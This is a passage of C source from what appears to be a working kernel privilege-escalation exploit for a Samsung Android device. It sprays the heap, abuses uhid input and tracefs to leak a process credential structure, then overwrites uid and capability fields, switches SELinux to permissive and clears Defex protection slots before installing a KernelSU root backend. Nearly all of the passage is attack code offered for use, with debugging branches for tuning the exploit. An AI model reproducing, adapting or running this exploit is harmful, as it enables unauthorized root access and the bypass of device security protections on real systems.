                    int cpu2 = g_oncpu[cpu2_i];
                    long n2 = read_cpu(cpu2, dv, BUF_BYTES);

                    if (n2 > 0)
                        trace_scan(dv, n2, dv_cb, &dvid);
                }
                free(dv);
            }
            hold_release();
            kill(victim, SIGKILL);
            waitpid(victim, NULL, WNOHANG);
            hold_kill_parker();
            close(gp[1]);
            close(rp[0]);
            return 0;
        }

        /* stop tracing, then scan the raw ring for the cred */
        wr(TR "/tracing_on", "0");
        if (getenv("ALLCRED"))
            cred = find_cred_scan(-1, slide);
        else
            cred = find_cred_scan(victim, slide);
        printf("[ch] cred=%#llx\n", cred);
        if (getenv("SLABWIN")) {
            static unsigned char msg[SPRAY_LEN];
            int found = 0;

            printf("[sw] frozen; A=%#llx target=%#llx", g_ftA, g_ftA + 0x100);
            puts("");
            int atA = 0;

            spray_drain();
            trace_clear();
            wr(TR "/tracing_on", "1");
            build_fixed(buf, g_ftA + 0x100, value);
            spray_spread(2048, 40, buf);
            wr(TR "/tracing_on", "0");
            {
                unsigned char *raw4 = malloc(BUF_BYTES);

                if (raw4) {
                    for (int cpu4_i = 0; cpu4_i < g_nonline; cpu4_i++) {
                        int cpu4 = g_oncpu[cpu4_i];
                        long n4 = read_cpu(cpu4, raw4, BUF_BYTES);

                        if (n4 <= 0)
                            continue;
                        for (size_t i4 = 32; i4 + 32 <= (size_t)n4; i4 += 4) {
                            if (u64(raw4, i4) == 0xffffffffULL)
                                continue;
                            for (int ci = 0; ci < g_ftN; ci++) {
                                if (u64(raw4, i4) == g_ftCand[ci]) {
                                    atA++;
                                    printf("[sw] alloc cand%d=%#llx req=%llu ci=%d",
                                           ci, g_ftCand[ci], u64(raw4, i4 + 16), atA);
                                    puts("");
                                }
                            }
                        }
                    }
                    free(raw4);
                }
            }
            printf("[sw] at_A=%d", atA);
            puts("");
            uhid_input_raw(fp, rep, sizeof(rep));
            usleep(300000);
            for (int p3 = 0; p3 < SPRAY_PAIRS; p3++) {
                for (;;) {
                    ssize_t n3 = recv(spray_fd[p3][1], msg, SPRAY_LEN,
                                      MSG_DONTWAIT);

                    if (n3 != (ssize_t)SPRAY_LEN)
                        break;
                    if (msg[0x100] == 0x05 && msg[0x101] == 0x00 &&
                        msg[0x102] == 0x0e && msg[0x103] == 0x00)
                        found++;
                }
            }
            printf("[sw] slab marker in window=%d", found);
            puts("");
            wr(TR "/tracing_on", "0");
            hold_release();
            hold_kill_parker();
            close(gp[1]);
            close(rp[0]);
            waitpid(victim, NULL, WNOHANG);
            return 0;
        }

        if (getenv("FREEVERIFY")) {
            static unsigned long long fv;
            static int fvhits;

            fv = cred;
            fvhits = 0;
            trace_clear();
            wr(TR "/tracing_on", "1");
            hold_release();
            usleep(2000000);
            wr(TR "/tracing_on", "0");
            {
                unsigned char *raw2 = malloc(BUF_BYTES);

                if (raw2) {
                    for (int cpu2_i = 0; cpu2_i < g_nonline; cpu2_i++) {
                        int cpu2 = g_oncpu[cpu2_i];
                        long n2 = read_cpu(cpu2, raw2, BUF_BYTES);

                        if (n2 <= 0)
                            continue;
                        for (long base2 = 0; base2 + (long)PAGE <= n2;
                             base2 += PAGE) {
                            unsigned long long commit2 =
                                u64(raw2, base2 + 8);
                            size_t o2 = (size_t)base2 + 16;
                            size_t end2 = (size_t)base2 + 16 + commit2;

                            if (end2 > (size_t)base2 + PAGE)
                                end2 = (size_t)base2 + PAGE;
                            for (size_t i2 = o2; i2 + 32 <= end2; i2 += 4) {
                                if (u64(raw2, i2 + 8) == fv ||
                                    u64(raw2, i2) == fv) {
                                    printf("[fv] rec site=%#llx val8=%#llx val0=%#llx\n",
                                           u64(raw2, i2), u64(raw2, i2 + 8),
                                           u64(raw2, i2));
                                    fvhits++;
                                }
                            }
                        }
                    }
                    free(raw2);
                }
            }
            printf("[fv] free records at cred=%d", fvhits);
            puts("");
            hold_kill_parker();
            close(gp[1]);
            close(rp[0]);
            waitpid(victim, NULL, WNOHANG);
            return 0;
        }

        if (getenv("CREDDUMP")) {
            unsigned char *rd = malloc(BUF_BYTES);

            if (rd) {
                for (int cpu2_i = 0; cpu2_i < g_nonline; cpu2_i++) {
                    int cpu2 = g_oncpu[cpu2_i];
                    long n2 = read_cpu(cpu2, rd, BUF_BYTES);

                    if (n2 <= 0)
                        continue;
                    for (size_t i2 = 32; i2 + 32 <= (size_t)n2; i2 += 4) {
                        if (u32(rd, i2 - 4) != (unsigned)victim)
                            continue;
                        if (u64(rd, i2 + 16) != 184ULL &&
                            u64(rd, i2 + 16) != 216ULL)
                            continue;
                        printf("[cd2] pid=%u site=%#llx req=%llu alloc=%llu ptr=%#llx",
                               u32(rd, i2 - 4), u64(rd, i2),
                               u64(rd, i2 + 16), u64(rd, i2 + 24),
                               u64(rd, i2 + 8));
                        puts("");
                    }
                }
                free(rd);
            }
            wr(TR "/tracing_on", "0");
            hold_release();
            kill(victim, SIGKILL);
            waitpid(victim, NULL, WNOHANG);
            hold_kill_parker();
            close(gp[1]);
            close(rp[0]);
            return 0;
        }

        if (getenv("PREPOST")) {
            int pre = 0, post = 0;
            unsigned char *rp2;

            rp2 = malloc(BUF_BYTES);
            trace_clear();
            wr(TR "/tracing_on", "1");
            usleep(400000);
            wr(TR "/tracing_on", "0");
            if (rp2) {
                struct pp_ctx pc = { cred, 0 };

                for (int cpu2_i = 0; cpu2_i < g_nonline; cpu2_i++) {
                    int cpu2 = g_oncpu[cpu2_i];
                    long n2 = read_cpu(cpu2, rp2, BUF_BYTES);

                    if (n2 > 0)
                        trace_scan(rp2, n2, pp_cb, &pc);
                }
                pre = pc.hits;
            }
            printf("[pp] state_after_pre=%c", proc_state(victim));
            puts("");
            wr(TR "/tracing_on", "1");
            hold_release();
            usleep(600000);
            wr(TR "/tracing_on", "0");
            if (rp2) {
                struct pp_ctx pc = { cred, 0 };

                for (int cpu2_i = 0; cpu2_i < g_nonline; cpu2_i++) {
                    int cpu2 = g_oncpu[cpu2_i];
                    long n2 = read_cpu(cpu2, rp2, BUF_BYTES);

                    if (n2 > 0)
                        trace_scan(rp2, n2, pp_cb, &pc);
                }
                post = pc.hits;
                free(rp2);
            }
            printf("[pp] cred=%#llx pre=%d post=%d state_before=%c", cred, pre,
                   post, proc_state(victim));
            puts("");
            hold_kill_parker();
            close(gp[1]);
            close(rp[0]);
            waitpid(victim, NULL, WNOHANG);
            return 0;
        }

        if (getenv("ROOTW")) {
            char rb[128];
            int n = 0;
            long dl;
            int caponly = getenv("CAPONLY") ? atoi(getenv("CAPONLY")) : 0;
            static const unsigned long long zoff[5] = { 0x08, 0x10, 0x18, 0x20, 0x28 };
            static const unsigned long long foff[10] = {
                0x30, 0x32, 0x38, 0x3a, 0x40, 0x42, 0x48, 0x4a, 0x50, 0x52
            };

            printf("[rw] caponly=%d rootw=%d\n", caponly, getenv("ROOTW") ? 1 : 0);
            /* The upstream ROOTW path returned before its later !cred guard.
             * Never turn a failed credential leak into writes near address 0.
             * The window itself was not written, so take another of the
             * twelve tries instead of ending the boot. */
            if (!cred || (cred >> 48) != 0xffffULL) {
                printf("[-] refusing invalid credential pointer: %#llx\n", cred);
                wr(TR "/tracing_on", "0");
                hold_release();
                kill(victim, SIGKILL);
                waitpid(victim, NULL, WNOHANG);
                hold_kill_parker();
                close(gp[1]);
                close(rp[0]);
                continue;
            }
            if (getenv("SELINUX")) {
                spray_drain();
                build_zero(buf, ADDR_SELINUX_STATE - 7 + slide, value);
                spray_spread(2048, 40, buf);
                uhid_input_raw(fp, rep, sizeof(rep));
                usleep(120000);
                puts("[rw] selinux permissive issued");
            }
            /* Clear Defex PED creds_fast_hash slot for victim tgid (S26U). */
            if (ADDR_CREDS_HASH) {
                unsigned long long slot = ADDR_CREDS_HASH + slide + ((unsigned long long)victim * 8ULL);
                int hv = store_verified(fp, buf, slot, 0, value);
                printf("[rw] defex slot cleared tgid=%d slot=%#llx verified=%d\n", (int)victim, slot, hv);
            }
            for (int u = 0; u < 5 && !caponly; u++) {
                int hv = store_verified(fp, buf, cred + zoff[u], 0, value);
                char st = proc_state(victim);
                printf("[rw] zero @%#llx verified=%d state=%c\n", zoff[u], hv, st);
                /* keep going even if state flips; some writes may still land */
            }
            if (getenv("IDKILL")) {
                printf("[rw] kill victim; cred=%#llx", cred);
                puts("");
                kill(victim, SIGKILL);
                usleep(100000);
                printf("[rw] state=%c", proc_state(victim));
                puts("");
                hold_release();
                waitpid(victim, NULL, WNOHANG);
                hold_kill_parker();
                close(gp[1]);
                close(rp[0]);
                return 0;
            }
            if (getenv("IDONLY")) {
                usleep(50000);
                wr(TR "/tracing_on", "0");
                hold_release();
                fcntl(rp[0], F_SETFL, O_NONBLOCK);
                dl = now_ms() + 3000;
                while (now_ms() < dl && n <= 0) {
                    n = (int)read(rp[0], rb, sizeof(rb) - 1);
                    if (n > 0)
                        break;
                    usleep(10000);
                }
                if (n > 0) {
                    rb[n] = 0;
                    printf("[rw] result: %s", rb);
                } else {
                    puts("[rw] no result");
                }
                hold_kill_parker();
                close(gp[1]);
                close(rp[0]);
                return 0;
            }
            for (int u = 0; u < 10; u++) {
                int hv = store_verified(fp, buf, cred + foff[u], 1, value);

                printf("[rw] fixed @%#llx verified=%d state=%c", foff[u], hv,
                       proc_state(victim));
                puts("");
                if (proc_state(victim) != 'D')
                    break;
            }
            usleep(50000);
            wr(TR "/tracing_on", "0");
            hold_release();
            fcntl(rp[0], F_SETFL, O_NONBLOCK);
            dl = now_ms() + 3000;
            while (now_ms() < dl && n <= 0) {
                n = (int)read(rp[0], rb, sizeof(rb) - 1);
                if (n > 0)
                    break;
                usleep(10000);
            }
            if (n > 0) {
                rb[n] = 0;
                printf("[rw] result: %s", rb);
            } else {
                puts("[rw] no result");
            }
            hold_kill_parker();
            close(gp[1]);
            close(rp[0]);
            return ksu_finish();
        }

        if (getenv("ONLY18")) {
            char rb[128];
            int n = 0;
            long dl;
            int hv = store_verified(fp, buf, cred + 0x18, 1, value);

            printf("[o18] euid store fixed verified=%d", hv);
            puts("");
            usleep(500000);
            wr(TR "/tracing_on", "0");
            hold_release();
            fcntl(rp[0], F_SETFL, O_NONBLOCK);
            dl = now_ms() + 3000;
            while (now_ms() < dl && n <= 0) {
                n = (int)read(rp[0], rb, sizeof(rb) - 1);
                if (n > 0)
                    break;
                usleep(10000);
            }
            if (n > 0) {
                rb[n] = 0;
                printf("[o18] result: %s", rb);
            } else {
                puts("[o18] no result");
            }
            hold_kill_parker();
            close(gp[1]);
            close(rp[0]);
            return 0;
        }

        if (getenv("ALLCRED")) {
            printf("[ac] victim=%d all prepare_creds records:", (int)victim);
            puts("");
            find_cred_scan(-1, slide);
            wr(TR "/tracing_on", "0");
            hold_release();
            kill(victim, SIGKILL);
            waitpid(victim, NULL, WNOHANG);
            hold_kill_parker();
            close(gp[1]);
            close(rp[0]);
            return 0;
        }

        if (getenv("USAGE0")) {
            char rb[128];
            int n = 0;
            long dl;

            spray_drain();
            build_zero(buf, cred + 0x00, value);
            spray_spread(2048, 40, buf);
            uhid_input_raw(fp, rep, sizeof(rep));
            usleep(300000);
            puts("[u0] usage zero issued");
            wr(TR "/tracing_on", "0");
            hold_release();
            fcntl(rp[0], F_SETFL, O_NONBLOCK);
            dl = now_ms() + 3000;
            while (now_ms() < dl && n <= 0) {
                n = (int)read(rp[0], rb, sizeof(rb) - 1);
                if (n > 0)
                    break;
                usleep(10000);
            }
            if (n > 0) {
                rb[n] = 0;
                printf("[u0] survived: %s", rb);
            } else {
                puts("[u0] survived-no-result");
            }
            hold_kill_parker();
            close(gp[1]);
            close(rp[0]);
            return 0;
        }

        if (getenv("RETGTEST")) {
            unsigned long long par = SITE_PARANOID + slide;
            int wp = getenv("WINPAIR") ? atoi(getenv("WINPAIR")) : 0;
            int wfd = wp == 0 ? fp : (wp == 1 ? fp1 : fp2);

            for (int u = 0; u < 6; u++) {
                /* fixed@mlock, zero@mlock, fixed@paranoid, fixed@mlock,
                 * zero@paranoid, fixed@mlock */
                int zero = (u == 1 || u == 4);
                int at_par = (u == 2 || u == 4);
                unsigned long long tgt = par + (at_par ? 0 : 4);

                spray_drain();
                if (zero)
                    build_zero(buf, tgt, value);
                else
                    build_fixed(buf, tgt, value);
                spray_spread(2048, 40, buf);
                uhid_input_raw(wfd, rep, sizeof(rep));
                usleep(300000);
                printf("[rt] #%d %s@%s -> paranoid=%d mlock=%d", u,
                       zero ? "zero" : "fixed", at_par ? "paranoid" : "mlock",
                       read_int_file("/proc/sys/kernel/perf_event_paranoid"),
                       read_int_file("/proc/sys/kernel/perf_event_mlock_kb"));
                puts("");
            }
            wr(TR "/tracing_on", "0");
            hold_release();
            hold_kill_parker();
            close(gp[1]);
            close(rp[0]);
            waitpid(victim, NULL, WNOHANG);
            return 0;
        }

        if (getenv("WINTEST")) {
            int wp = getenv("WINPAIR") ? atoi(getenv("WINPAIR")) : 0;
            int wfd = wp == 0 ? fp : (wp == 1 ? fp1 : fp2);
            int pre = read_int_file("/proc/sys/kernel/perf_event_mlock_kb");

            printf("[wt] pre-window mlock=%d winpair=%d", pre, wp);
            puts("");
            spray_drain();
            build_fixed(buf, SITE_PARANOID + slide + 4, value);
            spray_spread(2048, 40, buf);
            uhid_input_raw(wfd, rep, sizeof(rep));
            usleep(300000);
            printf("[wt] in-window fixed@mlock -> %d",
                   read_int_file("/proc/sys/kernel/perf_event_mlock_kb"));
            puts("");
            spray_drain();
            build_zero(buf, SITE_PARANOID + slide + 4, value);
            spray_spread(2048, 40, buf);
            uhid_input_raw(wfd, rep, sizeof(rep));
            usleep(300000);
            printf("[wt] in-window zero@mlock -> %d",
                   read_int_file("/proc/sys/kernel/perf_event_mlock_kb"));
            puts("");
            printf("[wt] pre-window paranoid=%d",
                   read_int_file("/proc/sys/kernel/perf_event_paranoid"));
            puts("");
            wr(TR "/tracing_on", "0");
            hold_release();
            hold_kill_parker();
            close(gp[1]);
            close(rp[0]);
            waitpid(victim, NULL, WNOHANG);
            return 0;
        }
        if (!cred) {
            wr(TR "/tracing_on", "0");
            hold_release();
            kill(victim, SIGKILL);
            waitpid(victim, NULL, WNOHANG);
            hold_kill_parker();
            close(gp[1]);
            close(rp[0]);
            continue;
        }

    if (getenv("UIDTEST")) {
        char rb[128];
        int n = 0;
        long dl;
        static const unsigned long long offs[5] = { 0x08, 0x10, 0x18, 0x20, 0x4a };

        {
            int hv = spray_verify(buf, SITE_PARANOID + slide + 4, 0, value);

            uhid_input_raw(fp, rep, sizeof(rep));
            usleep(300000);
            printf("[ut] mech zero@mlock (rec=%d) -> %d", hv,
                   read_int_file("/proc/sys/kernel/perf_event_mlock_kb"));
        }
        puts("");
        {
            int hv = spray_verify(buf, SITE_PARANOID + slide + 4, 1, value);

            uhid_input_raw(fp, rep, sizeof(rep));
            usleep(300000);
            printf("[ut] mech fixed@mlock (rec=%d) -> %d", hv,
                   read_int_file("/proc/sys/kernel/perf_event_mlock_kb"));
        }
        puts("");
        if (getenv("UNS0")) {
            int hv = store_verified(fp, buf, cred + 0x90, 1, value);

            printf("[ut] store @0x90 (user_ns) fixed=1 verified=%d", hv);
            puts("");
        } else {
        for (int u = 0; u < 5; u++) {
            int fx = offs[u] == 0x4a ||
                     (offs[u] == 0x18 && getenv("UIDFIX")) ||
                     getenv("ALLFIX");
            int hv = store_verified(fp, buf, cred + offs[u], fx, value);

            printf("[ut] store @%#llx fixed=%d verified=%d", offs[u], fx,
                   hv);
            puts("");
        }
        }
        if (getenv("SETTLE"))
            usleep(2000000);
        spray_drain();
        build_zero(buf, SITE_PARANOID + slide + 4, value);
        spray_spread(2048, 40, buf);
        uhid_input_raw(fp, rep, sizeof(rep));
        usleep(300000);
        printf("[ut] mech2 zero@mlock -> %d",
               read_int_file("/proc/sys/kernel/perf_event_mlock_kb"));
        puts("");
        wr(TR "/tracing_on", "0");
        hold_release();
        fcntl(rp[0], F_SETFL, O_NONBLOCK);
        dl = now_ms() + 2000;
        while (now_ms() < dl && n <= 0) {
            n = (int)read(rp[0], rb, sizeof(rb) - 1);
            if (n > 0)
                break;
            usleep(10000);
        }
        if (n > 0) {
            rb[n] = 0;
            printf("[ut] result: %s", rb);
        } else {
            puts("[ut] no result");
        }
        hold_kill_parker();
        close(gp[1]);
        close(rp[0]);
        return 0;
    }

    if (getenv("BSONLY")) {
        char rb[128];
        int n = 0;
        long dl;

        spray_drain();
        build_fixed(buf, cred + 0x4a, value);
        spray_spread(2048, 40, buf);
        uhid_input_raw(fp, rep, sizeof(rep));
        usleep(300000);
        printf("[bs] bset store done");
        puts("");
        wr(TR "/tracing_on", "0");
        hold_release();
        fcntl(rp[0], F_SETFL, O_NONBLOCK);
        dl = now_ms() + 2000;
        while (now_ms() < dl && n <= 0) {
            n = (int)read(rp[0], rb, sizeof(rb) - 1);
            if (n > 0)
                break;
            usleep(10000);
        }
        if (n > 0) {
            rb[n] = 0;
            printf("[bs] result: %s", rb);
        } else {
            puts("[bs] no result");
        }
        hold_kill_parker();
        close(gp[1]);
        close(rp[0]);
        return 0;
    }

    if (getenv("DEBUG2")) {
        int ws = 0;

        spray_drain();
        build_fixed(buf, SITE_PARANOID + 4 + slide, value);
        spray_spread(2048, 40, buf);
        uhid_input_raw(fp, rep, sizeof(rep));
        usleep(300000);
        printf("[dbg2] in-window fixed mlock -> %d\n",
               read_int_file("/proc/sys/kernel/perf_event_mlock_kb"));
        spray_drain();
        build_zero(buf, cred + 0x18, value);
        spray_spread(2048, 40, buf);
        uhid_input_raw(fp, rep, sizeof(rep));
        usleep(300000);
        spray_drain();
        build_zero(buf, cred + 0x20, value);
        spray_spread(2048, 40, buf);
        uhid_input_raw(fp, rep, sizeof(rep));
        usleep(300000);
        printf("[dbg2] euid/fsuid zero writes done\n");
        wr(TR "/tracing_on", "0");
        hold_release();
        waitpid(victim, &ws, 0);
        printf("[dbg2] victim status=%#x (SIGKILL=9)\n", ws);
        hold_kill_parker();
        close(gp[1]);
        close(rp[0]);
        return 0;
    }

        /* caps: perm-low (pair0 retarget), perm-high (pair1 first),
         * bset (pair2 first).  300ms per write: the uhid worker must
         * process it before the holder is released (commit). */
        printf("[ch] caps stores");
        puts("");
        spray_drain();
        build_fixed(buf, cred + 0x3e, value);
        spray_spread(2048, 40, buf);
        uhid_input_raw(fp, rep, sizeof(rep));
        usleep(300000);
        spray_drain();
        build_fixed(buf, cred + 0x42, value);
        spray_spread(2048, 40, buf);
        uhid_input_raw(fp1, rep, sizeof(rep));
        usleep(300000);
        spray_drain();
        build_fixed(buf, cred + 0x46, value);
        spray_spread(2048, 40, buf);
        uhid_input_raw(fp2, rep, sizeof(rep));
        usleep(300000);

        wr(TR "/tracing_on", "0");
        printf("[ch] release holder\n");
        hold_release();
        /* read the capcheck result */
        {
            char rb[128];
            long dl = now_ms() + 2000;
            int n = 0;

            fcntl(rp[0], F_SETFL, O_NONBLOCK);
            while (now_ms() < dl && n <= 0) {
                n = (int)read(rp[0], rb, sizeof(rb) - 1);
                if (n > 0)
                    break;
                usleep(10000);
            }
            if (n > 0) {
                rb[n] = 0;
                printf("[ch] result: %s", rb);
                if (strstr(rb, "eff=0005000e0005000e"))
                    done = 1;
            } else {
                puts("[ch] no capcheck result");
            }
        }
        hold_kill_parker();
        close(gp[1]);
        close(rp[0]);
        waitpid(victim, NULL, WNOHANG);
        if (!done)
            break;
    }
    printf("CRED %s\n", done ? "OK" : "FAIL");
    if (!done)
        return 1;
    return ksu_finish();
}

int main(int argc, char **argv)
{
    /* The parker re-execs with an empty environment after the exec window has
     * already done its job. Exit as before, but do not run the profile gate or
     * print a false ROOT FAIL. Keeping it parked here would leave the fleet
     * alive while the victim and backend are starting. */
    if (argc > 1 && argv[1] && !strcmp(argv[1], "xsleep"))
        return 0;

    s26u_profile_init();
    /* RMGU validates the exact runtime profile, kernel, backend and boot
     * markers before exploit_main() can touch uhid, tracefs or kernel state.
     * ksu_materialize() is idempotent, so the later upstream call is harmless. */
    if (ksu_materialize() != 0) {
        printf("ROOT FAIL\n");
        fflush(stdout);
        return 1;
    }
    int r = exploit_main(argc, argv);

    /* Result 2 is an inconclusive native marker check, not a failed exploit.
     * Cve99491Launch accepts it only after a confirmed module load and the app
     * then verifies the backend through its native probe or su. */
    if (r != 0 && r != 2)
        printf("ROOT FAIL\n");
    fflush(stdout);
    return r;
}
